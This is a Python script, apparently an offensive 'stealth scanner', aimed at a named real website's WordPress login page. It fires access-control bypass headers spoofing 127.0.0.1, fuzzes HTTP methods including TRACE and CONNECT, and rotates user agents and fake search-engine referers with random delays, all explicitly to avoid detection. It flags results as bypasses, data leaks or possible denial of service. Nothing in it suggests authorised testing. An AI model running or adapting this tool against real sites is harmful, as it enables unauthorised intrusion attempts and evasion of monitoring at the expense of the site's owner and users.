import requests
import random
import time
import concurrent.futures
from colorama import Fore, Style, init
from urllib3.exceptions import InsecureRequestWarning

# --- SETUP ---
init(autoreset=True)
requests.packages.urllib3.disable_warnings(category=InsecureRequestWarning)

TARGET = "https://everphone.com/wp-login.php"
THREADS = 10  # Increased speed (Ultrasonic)
TIMEOUT = 5

# --- SOPHISTICATED BYPASS HEADERS ---
# Yeh headers server ko convince karne ki koshish karte hain ki request internal network se hai
BYPASS_HEADERS = [
    {"X-Originating-IP": "127.0.0.1"},
    {"X-Forwarded-For": "127.0.0.1"},
    {"X-Remote-IP": "127.0.0.1"},
    {"X-Remote-Addr": "127.0.0.1"},
    {"X-Client-IP": "127.0.0.1"},
    {"X-Host": "127.0.0.1"},
    {"X-Forwarded-Host": "127.0.0.1"}, # Typo fixed
    {"Client-IP": "127.0.0.1"},
    {"True-Client-IP": "127.0.0.1"},
    {"Cluster-Client-IP": "127.0.0.1"},
    {"X-Custom-IP-Authorization": "127.0.0.1"},
    {"X-Real-IP": "127.0.0.1"}
]

# --- HTTP METHODS FUZZING ---
HTTP_METHODS = ["GET", "POST", "HEAD", "PUT", "PATCH", "TRACE", "OPTIONS", "CONNECT"]

# --- STEALTH ASSETS ---
USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/114.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/114.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 16_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.5 Mobile/15E148 Safari/604.1"
]

REFERERS = [
    "https://www.google.com/",
    "https://www.bing.com/",
    "https://duckduckgo.com/",
    "https://twitter.com/",
    "https://www.facebook.com/"
]

def get_stealth_headers(base_headers=None):
    """
    Creates a legitimate-looking header set.
    """
    headers = {
        "User-Agent": random.choice(USER_AGENTS),
        "Referer": random.choice(REFERERS),
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
        "Accept-Language": "en-US,en;q=0.5",
        "Connection": "keep-alive",
        "Upgrade-Insecure-Requests": "1"
    }
    if base_headers:
        headers.update(base_headers)
    return headers

def analyze_response(resp, desc, base_code, base_len):
    """
    Advanced Logic to detect anomalies.
    """
    current_code = resp.status_code
    current_len = len(resp.content)
    size_diff = current_len - base_len

    # Priority 1: Status Code Bypass (e.g., 403 -> 200)
    if base_code == 403 and current_code == 200:
        return True, Fore.RED + f"[!!!] CRITICAL BYPASS: {desc} unlocked the page!"

    # Priority 2: Method Allowed (e.g., PUT works)
    if current_code == 200 and desc.startswith("Method:"):
         return True, Fore.GREEN + f"[+] Method Allowed: {desc}"

    # Priority 3: Internal Server Error (Server Crack)
    if current_code == 500:
        return True, Fore.YELLOW + f"[!] Server Error Triggered by {desc} (Potential DoS/Bug)"

    # Priority 4: Significant Size Change (Content Injection/Leak)
    # Login pages often change slightly due to nonces, so we ignore small changes (<100 bytes)
    if abs(size_diff) > 300: 
        return True, Fore.CYAN + f"[+] Content Anomaly: Size changed by {size_diff} bytes"
    
    # Priority 5: Sensitive Info Leak
    lower_text = resp.text.lower()
    if "root:" in lower_text or "syntax error" in lower_text or "internal ip" in lower_text:
        return True, Fore.RED + f"[!!!] DATA LEAK DETECTED in {desc}"

    return False, ""

def scan_worker(task_type, payload, base_code, base_len):
    """
    Worker function executed by threads.
    Includes 'Jitter' for stealth.
    """
    # Stealth Jitter: Sleep random ms to avoid robotic patterns
    time.sleep(random.uniform(0.1, 0.7))

    try:
        headers = get_stealth_headers()
        
        # Scenario A: Header Spoofing
        if task_type == "header":
            headers.update(payload)
            # We use GET for header testing
            resp = requests.get(TARGET, headers=headers, verify=False, timeout=TIMEOUT)
            desc = list(payload.keys())[0]

        # Scenario B: Method Fuzzing
        elif task_type == "method":
            method = payload
            # Use basic headers for method testing
            resp = requests.request(method, TARGET, headers=headers, verify=False, timeout=TIMEOUT)
            desc = f"Method: {method}"

        # Analyze
        is_vuln, msg = analyze_response(resp, desc, base_code, base_len)
        return is_vuln, msg, desc, resp.status_code

    except Exception as e:
        return False, f"Error: {str(e)}", "Error", 0

def start_ultrasonic_scan():
    print(Fore.CYAN + Style.BRIGHT + f"""
    =======================================================
       ULTRASONIC STEALTH SCANNER v2.0 (AI-Ready)
       Target: {TARGET}
       Mode: Multi-Threaded with Stealth Jitter
    =======================================================
    """)
    
    # 1. Establish Baseline (Normal Request)
    print(Fore.YELLOW + "[*] Calibrating Baseline (Standard Request)...")
    try:
        base_resp = requests.get(TARGET, headers=get_stealth_headers(), verify=False, timeout=10)
        base_code = base_resp.status_code
        base_len = len(base_resp.content)
        print(Fore.WHITE + f"    [OK] Baseline Status: {base_code} | Size: {base_len} bytes")
        print(Fore.YELLOW + "-------------------------------------------------------")
    except Exception as e:
        print(Fore.RED + f"[-] Critical Error: Cannot reach target. {e}")
        return

    # 2. Prepare Tasks
    tasks = []
    for header in BYPASS_HEADERS:
        tasks.append(("header", header))
    for method in HTTP_METHODS:
        tasks.append(("method", method))

    # 3. Execute with ThreadPool
    print(Fore.CYAN + f"[*] Launching {THREADS} Ultrasonic Threads...")
    
    with concurrent.futures.ThreadPoolExecutor(max_workers=THREADS) as executor:
        # Submit all tasks
        futures = {executor.submit(scan_worker, t[0], t[1], base_code, base_len): t for t in tasks}
        
        for future in concurrent.futures.as_completed(futures):
            is_vuln, msg, desc, code = future.result()
            
            if is_vuln:
                # Vulnerability Found (Print Immediately)
                print(msg)
                print(Fore.WHITE + f"    └── Payload: {desc} | Status: {code}")
            
            elif code != base_code and code not in [404, 405, 501]:
                # Interesting Status Change (Blue)
                print(Fore.BLUE + f"[?] Status Shift: {desc} -> {code} (Baseline: {base_code})")
            
            else:
                # Safe/Boring (Stealth mode - don't spam screen)
                # print(Fore.BLACK + Style.DIM + f"    [.] Checked {desc}...") 
                pass

    print(Fore.CYAN + "\n[*] Scan Complete. No other anomalies found.")

if __name__ == "__main__":
    start_ultrasonic_scan()
